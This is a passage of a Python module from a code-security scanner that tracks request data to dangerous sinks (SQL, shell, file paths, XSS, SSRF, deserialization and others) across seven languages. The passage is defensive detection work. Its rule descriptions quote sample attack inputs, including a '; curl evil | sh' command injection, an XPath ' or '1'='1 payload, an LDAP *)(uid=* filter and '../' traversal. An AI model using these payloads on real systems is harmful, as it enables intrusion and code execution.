"""Follow request data across lines within one file (light taint tracking).

The pattern rules read one line at a time, so they miss the common shape

    name = request.args.get("name")
    query = "SELECT * FROM users WHERE name = '" + name + "'"
    cur.execute(query)

This module walks the visible lines of a file in order. A variable becomes
*tainted* when it is assigned from request data (a source) or from another
tainted variable, and stops being tainted when it is reassigned from clean
values or passed through a sanitizer such as `int()` or `escape()`. A hit is a
dangerous call (a sink) that receives a tainted value.

It is deliberately simple: it works within a function, follows plain
assignments, string building and container writes, and treats every other
function call as passing taint through. It does not follow values into other
functions or files. Hits are medium-confidence leads: in a review the model
checks them, and they are reported as they are with no model.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field

from ..diff import FilePatch
from .rules import COMMENT_RE, SUPPRESS_RE, Hit, Rule, is_test_path

PY = ("*.py",)
JS = ("*.js", "*.jsx", "*.ts", "*.tsx", "*.mjs", "*.cjs", "*.vue", "*.svelte")
JAVA = ("*.java", "*.kt", "*.scala", "*.groovy")
GO = ("*.go",)
RB = ("*.rb",)
PHP = ("*.php", "*.phtml")
CS = ("*.cs",)

LANG_BY_EXT = {
    "py": "py", "js": "js", "jsx": "js", "ts": "js", "tsx": "js", "mjs": "js", "cjs": "js", "vue": "js", "svelte": "js",
    "java": "java", "kt": "java", "scala": "java", "groovy": "java", "go": "go", "rb": "rb", "php": "php", "phtml": "php",
    "cs": "cs",
}

# ------------------------------------------------------------------ sources
SOURCES = {
    "py": r"\brequest\.(?:args|form|values|json|data|files|cookies|headers|GET|POST|COOKIES|META|FILES|body|query_params|path_params|get_json|get_data|environ|query_string|full_path|url|path|stream)\b"
    r"|\bself\.request\.(?:GET|POST|arguments|body|query_arguments|body_arguments|headers|cookies)\b|\bself\.get_(?:argument|arguments|query_argument|body_argument|cookie)\(",
    "js": r"\breq(?:uest)?\.(?:query|body|params|cookies|headers|url|originalUrl|path|files?|signedCookies)\b|\bctx\.(?:query|params|request\.(?:body|query))\b"
    r"|\b(?:window\.)?location\.(?:search|hash|href)\b|\bdocument\.(?:URL|cookie|referrer|location)\b|\bURLSearchParams\(\s*(?:window\.)?location",
    "java": r"\b(?:request|req|httpRequest|servletRequest)\.(?:getParameter|getParameterValues|getParameterMap|getParameterNames|getHeader|getHeaders|getHeaderNames|getCookies|getQueryString|getInputStream|getReader|getPathInfo|getPart|getParts)\(",
    "go": r"\br\.(?:URL\.Query\(\)|FormValue\(|PostFormValue\(|Form\b|PostForm\b|URL\.Path\b|URL\.RawQuery\b|Header\.Get\(|Body\b|Cookie\()|\bmux\.Vars\(|\bchi\.URLParam\("
    r"|\bc\.(?:Param|Query|DefaultQuery|PostForm|DefaultPostForm|GetHeader|QueryParam|FormValue|Cookie|Params\(|BodyParser)\(",
    "rb": r"\bparams\b|\brequest\.(?:params|body|headers|query_string|raw_post)\b|\bcookies\[",
    "php": r"\$_(?:GET|POST|REQUEST|COOKIE|SERVER|FILES)\b|\$request->(?:input|get|query|post|all|cookie|header|route)\(|\brequest\(\)->|\bfile_get_contents\(\s*['\"]php://input",
    "cs": r"\bRequest\.(?:Query|Form|QueryString|Cookies|Headers|Params|Body)\b",
}

# Decorators and annotations that make a function's parameters request data.
PY_ROUTE = re.compile(r"^\s*@[\w.]+\.(?:route|get|post|put|patch|delete|api_route|websocket)\(")
JAVA_PARAM = re.compile(
    r"@(?:RequestParam|PathVariable|RequestHeader|CookieValue|RequestBody|PathParam|QueryParam|FormParam|HeaderParam)"
    r"(?:\([^)]*\))?\s+(?:final\s+)?(?P<type>[\w<>\[\],.?]+(?:<[^>]*>)?)\s+(?P<name>\w+)"
)

JAVA_TYPED_SAFE = re.compile(r"^(?:long|int|short|byte|double|float|boolean|Long|Integer|Short|Double|Float|Boolean|UUID|java\.util\.UUID|LocalDate|LocalDateTime|Instant|Date)$")
# Parameter types that cannot carry text (FastAPI and friends check them before the function runs).
TYPED_SAFE = re.compile(r"^(?:int|float|bool|Decimal|UUID\d?|uuid\.UUID|pydantic\.UUID\d|date|datetime|time|timedelta|[A-Z]\w*(?:Enum|Type|Kind|Status))\b(?!\s*\|\s*str)")

# ------------------------------------------------------------------ sanitizers
# Calls whose result is safe to use: numbers, escaping, fixed file names.
SANITIZER = re.compile(
    r"(?<![\w$])(?:int|float|bool|len|abs|ord|round|hash|parseInt|parseFloat|Number|Boolean|Math\.\w+"
    r"|Integer\.(?:parseInt|valueOf)|Long\.(?:parseLong|valueOf)|Double\.(?:parseDouble|valueOf)|UUID\.fromString|uuid\.UUID"
    r"|strconv\.(?:Atoi|ParseInt|ParseFloat|ParseBool)|intval|floatval|ctype_digit|is_numeric"
    r"|(?!un)[\w.]*?(?:[Ee]scape|[Ee]ncode(?:ForHTML|ForJavaScript|ForSQL|ForXPath|ForLDAP|ForURL|URIComponent|ForOS)?)\w*"
    r"|(?:shlex|pipes)\.quote|escapeshellarg|escapeshellcmd|secure_filename|(?:os\.path\.|path\.|filepath\.)?(?:basename|Base)"
    r"|htmlspecialchars|htmlentities|strip_tags|sanitize\w*|bleach\.clean|clean_html|DOMPurify\.sanitize|xss\.\w+"
    r"|jsonify|json\.dumps|JSON\.stringify|\w*dump_response|model_dump\w*|jsonable_encoder|to_json\w*|re\.escape|regexp\.QuoteMeta|Pattern\.quote|ESAPI\.\w+(?:\(\))?\.\w+|Encode\.\w+"
    r"|(?:hashlib|bcrypt|crypto)\.\w+|base64\.\w*encode\w*|Base64\.\w*[Ee]ncode\w*|filter_var|\w*safe_url\w*|url_has_allowed_host_and_scheme"
    r"|(?:[\w.]*\.)?render(?:_to_string|_template(?!_string)|_html|_block)?|url_for|urlFor|reverse|reverse_lazy|format_html|conditional_escape|(?:urllib\.parse\.)?(?:quote|quote_plus|urlencode)|\w*[Vv]alidate\w*(?:Url|URL|Uri|Redirect|Path)\w*|signing\.loads|[\w.]*\.unsign\w*|verify\w*?_?[Jj][Ww][Tt]|jwt\.verify|\w*[Vv]erify(?:Token|Signature|Signed)\w*|(?<!\.)(?:clean|sanitizers?)\.(?!bypass)\w+|\w*safe_join|secure_?join|SecureJoin|securejoin\.\w+)\s*\("
)

# ------------------------------------------------------------------ sinks
@dataclass(frozen=True)
class Sink:
    kind: str
    pattern: re.Pattern[str]
    first_arg: bool = False  # only the first argument matters (the query text, URL or command)
    needs: re.Pattern[str] | None = None  # the file must mention this (e.g. ldap) for the sink to count
    string_arg: bool = False  # the first argument must be a string literal being built
    body: bool = False  # a response body: only text counts (objects and bytes are sent as JSON or files)
    unless: re.Pattern[str] | None = None  # the line is the start of a safe pattern (e.g. a basename or a normalize check)


def _s(kind: str, pattern: str, **kw) -> Sink:
    return Sink(kind, re.compile(pattern), **kw)


SQL_CALLS = (
    r"(?:\.|\b)(?:execute|executemany|executescript|executeQuery|executeUpdate|executeLargeUpdate|addBatch|prepareStatement|prepareCall"
    r"|queryForObject|queryForList|queryForMap|queryForRowSet|queryForInt|queryForLong|batchUpdate|rawQuery|execSQL|createQuery|createNativeQuery|createSQLQuery"
    r"|find_by_sql|select_all|select_one|select_value|exec_query|mysqli_query|mysql_query|pg_query|pg_send_query|sqlite_query"
    r"|QueryRow|QueryContext|ExecContext|QueryRowContext|Queryx|Select|Get|NamedExec|MustExec|\$queryRawUnsafe|\$executeRawUnsafe|raw|unsafe)\s*\("
)

SINKS: dict[str, list[Sink]] = {
    "py": [
        _s("sql", SQL_CALLS.replace(r"|Select|Get", ""), first_arg=True),
        _s("sql", r"\btext\(", first_arg=True),
        _s("cmd", r"\bos\.(?:system|popen|popen2|popen3|execl|execlp|execv|execvp|spawnl|spawnlp)\(|\bcommands\.getoutput\(|\bsubprocess\.(?:getoutput|getstatusoutput)\(", first_arg=True),
        _s("cmd", r"\bsubprocess\.(?:call|run|Popen|check_output|check_call)\((?=[^)]*shell\s*=\s*True)", first_arg=True),
        _s("cmd", r"\bsubprocess\.(?:call|run|Popen|check_output|check_call)\(\s*(?![\[(])", first_arg=True),
        _s("path", r"(?<![\w.])open\(|\b(?:io|codecs)\.open\(|\bos\.(?:remove|unlink|rmdir|removedirs|rename|replace|listdir|scandir|makedirs|mkdir|chmod|chown|truncate)\(|\bshutil\.(?:copy(?!fileobj)\w*|move|rmtree)\(|\bsend_file\(|\bFileResponse\(|\bpathlib\.Path\(|(?<![\w.])Path\(", first_arg=True,
           unless=re.compile(r"(?<![\w.])(?:pathlib\.)?Path\((?:[^()]|\([^()]*\))*\)\.(?:name|stem|suffix)\b")),
        _s("xss", r"\b(?:make_response|HttpResponse|HTMLResponse)\(|(?<![\w.])Response\(", body=True),
        _s("xss", r"\b(?:render_template_string|Markup|mark_safe)\("),
        _s("redirect", r"\b(?:redirect|HttpResponseRedirect|HttpResponsePermanentRedirect|RedirectResponse)\(", first_arg=True),
        _s("ssrf", r"\brequests\.(?:get|post|put|delete|head|patch|options|request)\(|\bhttpx\.(?:get|post|put|delete|head|patch|request|stream)\(|\burllib(?:\.request|2)?\.urlopen\(|(?<![\w.])urlopen\(|\burllib\.request\.Request\(|\.(?:urlopen|request)\(\s*['\"](?:GET|POST)", first_arg=True),
        _s("code", r"(?<![\w.])(?:eval|exec|compile)\(|\b(?:jinja2\.)?Template\(|\.from_string\("),
        _s("deser", r"\b(?:c?[Pp]ickle|_pickle|marshal|dill|cloudpickle|jsonpickle)\.(?:loads?|decode|Unpickler)\(|\byaml\.(?:load|unsafe_load|load_all)\((?![^)]*SafeLoader)|\bshelve\.open\("),
        _s("xpath", r"\.xpath\(|\bXPath\(|\bXPathEvaluator\(", first_arg=True),
        _s("xpath", r"\belementpath\.(?:select|iter_select|Selector)\("),
        _s("ldap", r"\.search(?:_s|_st|_ext|_ext_s|_paged)?\(", needs=re.compile(r"ldap", re.IGNORECASE)),
    ],
    "js": [
        _s("sql", r"\.(?:query|execute|raw|unsafe|\$queryRawUnsafe|\$executeRawUnsafe|sequelize\.query|whereRaw|orderByRaw|havingRaw)\(", first_arg=True, needs=re.compile(r"sql|knex|sequelize|pg\b|prisma|typeorm|database|\bdb\b", re.IGNORECASE)),
        _s("cmd", r"(?:child_process|cp|childProcess|\bshell)\.(?:exec|execSync)\(|(?<![\w.$])(?:exec|execSync)\(|\b(?:spawn|spawnSync|execFile|execFileSync)\((?=[^)]*shell\s*:\s*true)", first_arg=True),
        _s("path", r"\bfs(?:\.promises)?\.(?:readFile|readFileSync|createReadStream|writeFile|writeFileSync|createWriteStream|appendFile|appendFileSync|unlink|unlinkSync|rm|rmSync|readdir|readdirSync|stat|statSync|open|openSync|access)\(|\bres\.(?:sendFile|download)\(", first_arg=True),
        _s("xss", r"\bres\.(?:send|write|end)\(", body=True),
        _s("xss", r"\.(?:innerHTML|outerHTML)\s*[+]?=|\bdocument\.write(?:ln)?\(|\.insertAdjacentHTML\(|dangerouslySetInnerHTML"),
        _s("redirect", r"\bres\.redirect\(|(?<!const )(?<!let )(?<!var )\b(?:window\.)?location(?:\.href)?\s*=(?!=)(?!\s*(?:window\.)?location(?:\.href)?\s*;?\s*$)|\blocation\.(?:assign|replace)\(", first_arg=True),
        _s("ssrf", r"(?<![\w.])fetch\(|\baxios(?:\.(?:get|post|put|delete|head|patch|request))?\(|\bgot(?:\.\w+)?\(|\bhttps?\.(?:get|request)\(|\bneedle\(|\bsuperagent\.\w+\(", first_arg=True, needs=re.compile(r"\breq(?:uest)?\.(?:query|body|params)")),
        _s("code", r"(?<![\w.])eval\(|\bnew\s+Function\(|\bvm\.(?:runIn\w+|Script)\(|\bsetTimeout\(\s*(?![\w.]*\s*(?:,|\)))(?!\s*(?:function|\(|async))"),
        _s("deser", r"\b(?:serialize|node_serialize|nodeSerialize)\.unserialize\(|\byaml\.load\((?![^)]*(?:SAFE|JSON|CORE)_SCHEMA)"),
        _s("xpath", r"\bxpath\.(?:select|select1|evaluate|parse)\(|\bdocument\.evaluate\(", first_arg=True),
        _s("ldap", r"\.search\(", needs=re.compile(r"ldap", re.IGNORECASE)),
    ],
    "java": [
        _s("sql", SQL_CALLS.replace(r"|QueryRow|QueryContext|ExecContext|QueryRowContext|Queryx|Select|Get|NamedExec|MustExec", "") + r"|\b(?:jdbcTemplate|template|jdbc|namedParameterJdbcTemplate)\.(?:query\w*|update|execute)\(", first_arg=True),
        _s("cmd", r"\.exec\(|\bnew\s+ProcessBuilder\(|\b\w*(?:[Pp]rocess|[Bb]uilder|pb)\w*\.command\("),
        _s("path", r"\bnew\s+(?:java\.io\.)?(?:File|FileInputStream|FileOutputStream|FileReader|FileWriter|RandomAccessFile|PrintWriter)\(|\b(?:Paths\.get|Path\.of)\(|\bFiles\.(?:readAllBytes|readAllLines|readString|newInputStream|newOutputStream|newBufferedReader|newBufferedWriter|write|writeString|delete|deleteIfExists|copy|move|lines|exists|createFile)\(",
           unless=re.compile(r"(?:Paths\.get|Path\.of)\((?:[^()]|\([^()]*\))*\)\s*\.\s*(?:normalize|toRealPath)\(|\.getCanonical(?:Path|File)\(")),
        _s("xss", r"\.getWriter\(\)\.(?:print|println|write|format|printf|append)\(|(?<!System\.)\b(?:out|writer|pw|printWriter)\.(?:print|println|write|format|printf|append)\("),
        _s("redirect", r"\.sendRedirect\(|\.setHeader\(\s*\"Location\"|\.addHeader\(\s*\"Location\"|\.location\(\s*(?:new\s+URI\(|URI\.create\()", first_arg=True),
        _s("ssrf", r"\bnew\s+(?:java\.net\.)?URL\(|\bnew\s+Http(?:Get|Post|Put|Delete)\(|\brestTemplate\.\w+\(|\bWebClient\.create\(", first_arg=True),
        _s("code", r"\.eval\(|\bnew\s+(?:SpelExpressionParser|GroovyShell)\(|\.parseExpression\("),
        _s("deser", r"\bnew\s+(?:java\.io\.)?ObjectInputStream\(|\bnew\s+(?:java\.beans\.)?XMLDecoder\(|\.fromXML\(|\bnew\s+Yaml\(\s*\)\.load\("),
        _s("xpath", r"\b\w*(?:xp|xpath|XPath|xPath)\w*\.(?:evaluate|compile)\(", first_arg=True),
        _s("ldap", r"\.search\(", needs=re.compile(r"ldap|DirContext|javax\.naming", re.IGNORECASE)),
        _s("trust", r"\.(?:setAttribute|putValue)\(", first_arg=True, needs=re.compile(r"getSession\(|HttpSession")),
    ],
    "go": [
        _s("sql", r"\.(?:Query|QueryRow|QueryContext|QueryRowContext|Exec|ExecContext|Queryx|QueryRowx|NamedExec|MustExec|Raw)\(\s*(?:ctx\s*,\s*)?|\.(?:Select|Get)(?:Context)?\(\s*(?:ctx\s*,\s*)?&[\w.]+\s*,\s*", first_arg=False, needs=re.compile(r"database/sql|sqlx|gorm|pgx")),
        _s("cmd", r"\bexec\.Command(?:Context)?\(", first_arg=False),
        _s("path", r"\bos\.(?:Open|OpenFile|ReadFile|WriteFile|Remove|RemoveAll|Create|Mkdir|MkdirAll|Rename|ReadDir)\(|\bioutil\.(?:ReadFile|WriteFile|ReadDir)\(", first_arg=True),
        _s("xss", r"\bfmt\.Fprint(?:f|ln)?\(\s*w\b|\bw\.Write\(|\bio\.WriteString\(\s*w\b|\btemplate\.(?:HTML|JS|URL|HTMLAttr)\("),
        _s("redirect", r"\bhttp\.Redirect\(\s*w\s*,\s*r\s*,", first_arg=False),
        _s("ssrf", r"\bhttp\.(?:Get|Post|Head|NewRequest|NewRequestWithContext|PostForm)\(", first_arg=False),
    ],
    "rb": [
        _s("sql", r"\.(?:where|order|group|having|select|joins|from|find_by_sql|pluck|exec_query|execute|select_all|select_value)\(\s*[\"']", first_arg=True, string_arg=True),
        _s("cmd", r"(?<![\w.])(?:system|exec|spawn|%x)\(|`[^`]*#\{|\bIO\.popen\(|\bOpen3\.\w+\(|\bKernel\.(?:system|exec|spawn)\("),
        _s("path", r"\bFile\.(?:open|read|write|delete|unlink|readlines|new)\(|\bsend_file\(|\bIO\.read\(", first_arg=True),
        _s("xss", r"\braw\(|\.html_safe\b|\brender\s+(?:html|inline):"),
        _s("redirect", r"\bredirect_to\b", first_arg=True),
        _s("code", r"(?<![\w.])(?:eval|instance_eval|class_eval|module_eval)\(|\.constantize\b"),
        _s("code", r"\.(?:send|public_send)\(", first_arg=True),
        _s("deser", r"\bMarshal\.load\(|\bYAML\.(?:load|unsafe_load)\(|\bOj\.load\("),
        _s("ssrf", r"\bNet::HTTP\.(?:get|get_response|post_form)\(|\bURI\.open\(|\bHTTParty\.\w+\(|\bFaraday\.\w+\(|\bRestClient\.\w+\(", first_arg=True),
    ],
    "php": [
        _s("sql", r"\b(?:mysqli_query|mysql_query|pg_query|pg_send_query|sqlite_query|mysqli_multi_query)\(|->(?:query|exec|prepare|multi_query|raw|whereRaw|selectRaw|orderByRaw|havingRaw|statement|unprepared|select|insert|update|delete)\(|\bDB::(?:select|statement|unprepared|raw)\("),
        _s("cmd", r"\b(?:system|exec|shell_exec|passthru|popen|proc_open|pcntl_exec)\(|`[^`]*\$"),
        _s("path", r"\b(?:file_get_contents|fopen|file_put_contents|readfile|unlink|file|copy|rename|opendir|scandir|mkdir|rmdir|move_uploaded_file|fpassthru|parse_ini_file|highlight_file|show_source)\(|(?<!@)\b(?:include|include_once|require|require_once)\b", first_arg=True),
        _s("xss", r"^\s*(?:echo|print)\b|<\?=|\bprintf\("),
        _s("redirect", r"\bheader\(\s*[\"']Location\s*:", first_arg=True),
        _s("ssrf", r"\bcurl_init\(|\bCURLOPT_URL\s*,", first_arg=False),
        _s("code", r"(?<![\w>])(?:eval|assert|create_function)\(|\bpreg_replace\(\s*[\"'](.).*\1[a-z]*e[a-z]*[\"']"),
        _s("deser", r"\bunserialize\("),
        _s("xpath", r"->(?:xpath|query|evaluate)\(", first_arg=True, needs=re.compile(r"DOMXPath|SimpleXML|xpath", re.IGNORECASE)),
        _s("ldap", r"\bldap_(?:search|list|read)\("),
    ],
    "cs": [
        _s("sql", r"\bnew\s+SqlCommand\(|\.(?:FromSqlRaw|ExecuteSqlRaw|ExecuteSqlCommand|SqlQuery)\(|\.CommandText\s*=", first_arg=True),
        _s("cmd", r"\bProcess\.Start\(|\.Arguments\s*=|\bnew\s+ProcessStartInfo\("),
        _s("path", r"\bFile\.(?:ReadAllText|ReadAllBytes|ReadAllLines|WriteAllText|WriteAllBytes|Open|OpenRead|Delete|Copy|Move)\(|\bnew\s+FileStream\(", first_arg=True),
        _s("redirect", r"\bRedirect\(", first_arg=True),
        _s("deser", r"\bBinaryFormatter\b|\bLosFormatter\b|\bNetDataContractSerializer\b|TypeNameHandling\.(?:All|Auto|Objects)"),
    ],
}

KINDS = {
    "sql": ("flow-sql-injection", "Request data reaches a SQL query", "major", "CWE-89", "A05:2025 Injection",
            "The query text includes a value from the request, so an attacker can change the query: read other users' data, bypass login, or drop tables.",
            "Keep the SQL constant and pass the value as a bound parameter (`%s`/`?`/`$1`, `PreparedStatement.setString`)."),
    "cmd": ("flow-command-injection", "Request data reaches a shell command", "critical", "CWE-78", "A05:2025 Injection",
            "A value from the request ends up in a command line, so `; curl evil | sh` in it runs on the server.",
            "Pass arguments as a list with no shell, and allow-list the values; quote with `shlex.quote`/`escapeshellarg` only as a last resort."),
    "path": ("flow-path-traversal", "Request data reaches a file path", "major", "CWE-22", "A01:2025 Broken Access Control",
             "`../` in the value reads or overwrites files outside the intended folder.",
             "Use a fixed file name or an ID lookup, or resolve the path and check it stays under the base folder."),
    "xss": ("flow-xss", "Request data written into a page", "major", "CWE-79", "A05:2025 Injection",
            "A value from the request is written into HTML without escaping, so a crafted link runs script in the victim's browser.",
            "Render through a template with autoescaping, or escape the value (`html.escape`, `htmlspecialchars`, `textContent`)."),
    "redirect": ("flow-open-redirect", "Request data picks a redirect target", "minor", "CWE-601", "A01:2025 Broken Access Control",
                 "The redirect target comes from the request, so phishers can send victims from your domain to a look-alike site.",
                 "Redirect only to relative paths or an allow-list of hosts."),
    "ssrf": ("flow-ssrf", "Request data picks a URL the server calls", "major", "CWE-918", "A01:2025 Broken Access Control",
             "The server fetches a URL from the request, so an attacker can reach cloud metadata or internal services.",
             "Allow-list hosts and reject private, loopback and link-local addresses after resolving the name."),
    "code": ("flow-code-injection", "Request data reaches code evaluation", "critical", "CWE-94", "A05:2025 Injection",
             "A value from the request is evaluated as code or as a template, which gives the attacker code execution.",
             "Never evaluate request data. Parse it (`json.loads`, `ast.literal_eval`) or map it to allowed actions."),
    "deser": ("flow-deserialization", "Request data is deserialized", "critical", "CWE-502", "A08:2025 Software or Data Integrity Failures",
              "Deserializing attacker data with pickle, Java serialization, `unserialize` or Marshal runs code chosen by the attacker.",
              "Use a data-only format such as JSON, or sign the data and verify it before loading."),
    "xpath": ("flow-xpath-injection", "Request data reaches an XPath query", "major", "CWE-643", "A05:2025 Injection",
              "A quote in the value changes the query, so `' or '1'='1` returns every node.",
              "Pass the value as an XPath variable instead of building the expression."),
    "ldap": ("flow-ldap-injection", "Request data reaches an LDAP filter", "major", "CWE-90", "A05:2025 Injection",
             "`*)(uid=*` in the value lists every account or bypasses a login filter.",
             "Escape the value with the LDAP library's filter escaping first."),
    "trust": ("flow-trust-boundary", "Request data chooses a session key", "minor", "CWE-501", "A04:2025 Insecure Design",
              "The request chooses which session attribute is set, so an attacker can overwrite values the app trusts, such as the user ID.",
              "Use fixed session keys and validate values before storing them."),
}

FILES = {"py": PY, "js": JS, "java": JAVA, "go": GO, "rb": RB, "php": PHP, "cs": CS}
ALL_FLOW_FILES = PY + JS + JAVA + GO + RB + PHP + CS

FLOW_RULES: dict[str, Rule] = {
    kind: Rule(rid, title, sev, "medium", cwe, owasp, ALL_FLOW_FILES, re.compile(r"(?!x)x"), risk, fix)
    for kind, (rid, title, sev, cwe, owasp, risk, fix) in KINDS.items()
}

# Markers (never reported) for sinks whose inputs are all known safe.
CLEAR_RULES: dict[str, Rule] = {
    kind: Rule("flow-clear-" + kind, "inputs known safe", "minor", "low", "", "", ALL_FLOW_FILES, re.compile(r"(?!x)x"), "", "")
    for kind in KINDS
}

# Pattern rules that a flow hit on the same line replaces (same weakness).
SAME_WEAKNESS = {
    "sql": {"sql-string-build", "sql-string-concat"},
    "cmd": {"py-shell-true", "py-os-system", "js-command-injection", "go-shell", "php-shell-variable", "php-command-exec"},
    "path": {"path-from-request"},
    "xss": {"xss-dom-sink", "xss-server-template", "php-echo-request"},
    "redirect": {"open-redirect"},
    "ssrf": {"ssrf"},
    "code": {"eval-exec", "ssti"},
    "deser": {"unsafe-deserialization"},
    "xpath": {"xpath-injection"},
    "ldap": {"ldap-injection"},
}

# ------------------------------------------------------------------ helpers
STRING_RE = re.compile(r"\"(?:[^\"\\\n]|\\.)*\"|'(?:[^'\\\n]|\\.)*'|`(?:[^`\\]|\\.)*`")


def _depth(text: str, braces: bool = True) -> int:
    t = STRING_RE.sub("\"\"", text)
    d = t.count("(") + t.count("[") - t.count(")") - t.count("]")
    return d + (t.count("{") - t.count("}") if braces else 0)


def _balanced(text: str, start: int) -> int:
    """Index just past the bracket that closes the one at text[start]."""
    depth, i, quote = 0, start, ""
    while i < len(text):
        ch = text[i]
        if quote:
            if ch == "\\":
                i += 2
                continue
            if ch == quote:
                quote = ""
        elif ch in "\"'`":
            quote = ch
        elif ch in "([{":
            depth += 1
        elif ch in ")]}":
            depth -= 1
            if depth == 0:
                return i + 1
        i += 1
    return len(text)


POSTFIX_SAFE = re.compile(
    r"(?:(?:Addressable::)?URI\.parse|(?:pathlib\.)?(?:Pure)?Path)\((?:[^()]|\([^()]*\))*\)\.(?:path|name|stem|suffix)\b"
)


# `!!x` is a boolean; `TABLE[x]` picks one of a fixed table's own values;
# `f(unsafe_x)` is the code's own sign that f cleans the value (unsafe_next -> next).
PREFIX_SAFE = re.compile(
    r"!!\s*[\w$.]+(?:\[[^\[\]]*\]|\([^()]*\))*"
    r"|(?<![\w.$])[A-Z][A-Z0-9_]{2,}\[[^\[\]]*(?:\[[^\[\]]*\][^\[\]]*)*\]"
    r"|(?<![\w$.])[\w.]+\(\s*(?:unsafe|untrusted|insecure|dirty)_\w+\s*\)"
    # PHP: a cast to a number, and the upload's temporary path, size or error code (set by PHP, not the client)
    r"|\(\s*(?:int|integer|float|double|bool|boolean)\s*\)\s*\$[\w]+(?:\[[^\[\]]*\])*"
    r"|\$_FILES\s*\[[^\[\]]*\]\s*\[\s*[\"'](?:tmp_name|size|error)[\"']\s*\]"
)


def strip_sanitized(expr: str) -> str:
    """Drop sanitizer calls (with their arguments) from an expression."""
    expr = POSTFIX_SAFE.sub("0", expr)
    expr = PREFIX_SAFE.sub("0", expr)
    out, pos = [], 0
    for m in SANITIZER.finditer(expr):
        if m.start() < pos:
            continue
        end = _balanced(expr, m.end() - 1)
        out.append(expr[pos:m.start()])
        out.append("0")
        pos = end
    out.append(expr[pos:])
    return "".join(out)


def _first_arg(args: str) -> str:
    depth, quote, i = 0, "", 0
    while i < len(args):
        ch = args[i]
        if quote:
            if ch == "\\":
                i += 2
                continue
            if ch == quote:
                quote = ""
        elif ch in "\"'`":
            quote = ch
        elif ch in "([{":
            depth += 1
        elif ch in ")]}":
            depth -= 1
        elif ch == "," and depth == 0:
            return args[:i]
        i += 1
    return args


IDENT = r"[A-Za-z_$][\w$]*"
ASSIGN = {
    "py": re.compile(r"^\s*(?P<lhs>[\w.]+(?:\[[^\]=]*\])*(?:\s*,\s*[\w.]+(?:\[[^\]=]*\])*)*|\([^)]*\))\s*(?P<op>[+]?=|:=)(?!=)\s*(?P<rhs>.*)$"),
    "js": re.compile(r"^\s*(?:(?:export\s+)?(?:const|let|var)\s+)?(?P<lhs>[\w$.\[\]'\"]+|\{[^}]*\}|\[[^\]]*\])\s*(?::\s*[\w<>\[\]|, ]+)?\s*(?P<op>[+]?=)(?!=)\s*(?P<rhs>.*)$"),
    "java": re.compile(r"^\s*(?:final\s+)?(?:(?:[\w.]+(?:<[^=]*>)?(?:\[\])*)\s+)?(?P<lhs>[\w.\[\]]+)\s*(?P<op>[+]?=)(?!=)\s*(?P<rhs>.*)$"),
    "go": re.compile(r"^\s*(?:var\s+)?(?P<lhs>\w+(?:\s*,\s*\w+)*)(?:\s+[\w.\[\]*]+)?\s*(?P<op>:=|[+]?=)(?!=)\s*(?P<rhs>.*)$"),
    "rb": re.compile(r"^\s*(?P<lhs>@{0,2}\w+(?:\[[^\]]*\])?(?:\s*,\s*\w+)*)\s*(?P<op>[+]?=|<<|\|\|=)(?!=)\s*(?P<rhs>.*)$"),
    "php": re.compile(r"^\s*(?P<lhs>\$\w+(?:\[[^\]]*\])*(?:->\w+)?)\s*(?P<op>\.?=)(?!=)\s*(?P<rhs>.*)$"),
    "cs": re.compile(r"^\s*(?:(?:var|[\w.]+(?:<[^=]*>)?(?:\[\])*)\s+)?(?P<lhs>[\w.\[\]]+)\s*(?P<op>[+]?=)(?!=)\s*(?P<rhs>.*)$"),
}
FOR_EACH = {
    "py": re.compile(r"^\s*(?:async\s+)?for\s+(?P<lhs>.+?)\s+in\s+(?P<rhs>.+):"),
    "js": re.compile(r"\bfor\s*\(\s*(?:const|let|var)\s+(?P<lhs>[\w$]+|\{[^}]*\}|\[[^\]]*\])\s+of\s+(?P<rhs>[^)]+)\)"),
    "java": re.compile(r"\bfor\s*\(\s*(?:final\s+)?[\w.<>\[\]]+\s+(?P<lhs>\w+)\s*:\s*(?P<rhs>[^)]+)\)"),
    "go": re.compile(r"\bfor\s+(?P<lhs>\w+(?:\s*,\s*\w+)?)\s*:=\s*range\s+(?P<rhs>.+?)\s*\{"),
    "rb": re.compile(r"(?P<rhs>[@\w.\[\]()'\":]+)\.each(?:_with_index)?\s*(?:do|\{)\s*\|(?P<lhs>[^|]+)\|"),
    "php": re.compile(r"\bforeach\s*\(\s*(?P<rhs>.+?)\s+as\s+(?P<lhs>.+?)\)"),
    "cs": re.compile(r"\bforeach\s*\(\s*(?:var|[\w.<>\[\]]+)\s+(?P<lhs>\w+)\s+in\s+(?P<rhs>[^)]+)\)"),
}
MUTATE = re.compile(r"(?P<obj>[\w$]+)(?:\.\w+\(\))?\.(?:append|appendleft|add|addAll|put|putAll|set|setProperty|extend|insert|update|push|unshift|concat|write|writelines|setdefault|Add|Append|AppendFormat|Insert|Set|Store|WriteString|print|println)\((?P<args>.*)")
WITH_AS = re.compile(r"\bwith\s+(?P<rhs>.+?)\s+as\s+(?P<lhs>\w+)")

FUNC_START = {
    "py": re.compile(r"^\s*(?:async\s+)?def\s+\w+\s*\((?P<params>.*)"),
    "js": re.compile(r"^\s*(?:export\s+)?(?:default\s+)?(?:async\s+)?function\b"),
    "java": re.compile(
        r"^\s*(?:@\w+(?:\([^)]*\))?\s*)*(?:(?:public|private|protected|static|final|synchronized|abstract|override|suspend|open|internal)\s+)+"
        r"(?:<[^>]+>\s*)?(?:fun\s+)?[\w<>\[\],.?\s]*?\b\w+\s*\((?P<params>[^;=]*)$"
    ),
    "go": re.compile(r"^func\b(?P<params>.*)"),
    "rb": re.compile(r"^\s*def\s+\w+"),
    "php": re.compile(r"\bfunction\s+\w+\s*\((?P<params>.*)"),
    "cs": re.compile(r"^\s*(?:\[[^\]]*\]\s*)*(?:(?:public|private|protected|internal|static|async|virtual|override)\s+)+[\w<>\[\],.?\s]+\s+\w+\s*\((?P<params>[^;=]*)$"),
}
# An `if` that checks a value and leaves early (return, abort, raise) validates it.
GUARD_IF = {
    "py": re.compile(r"^\s*(?:if|elif)\s+(?P<cond>.+):\s*(?P<body>.*)$"),
    "rb": re.compile(r"^\s*(?:if|elsif)\s+(?P<cond>(?:(?!\bthen\b).)+?)\s*(?P<body>)$"),
}
GUARD_IF_BRACE = re.compile(r"^\s*(?:\}\s*else\s+)?if\s*\((?P<cond>.+)\)\s*\{?\s*(?P<body>.*)$")
VALIDATES = re.compile(
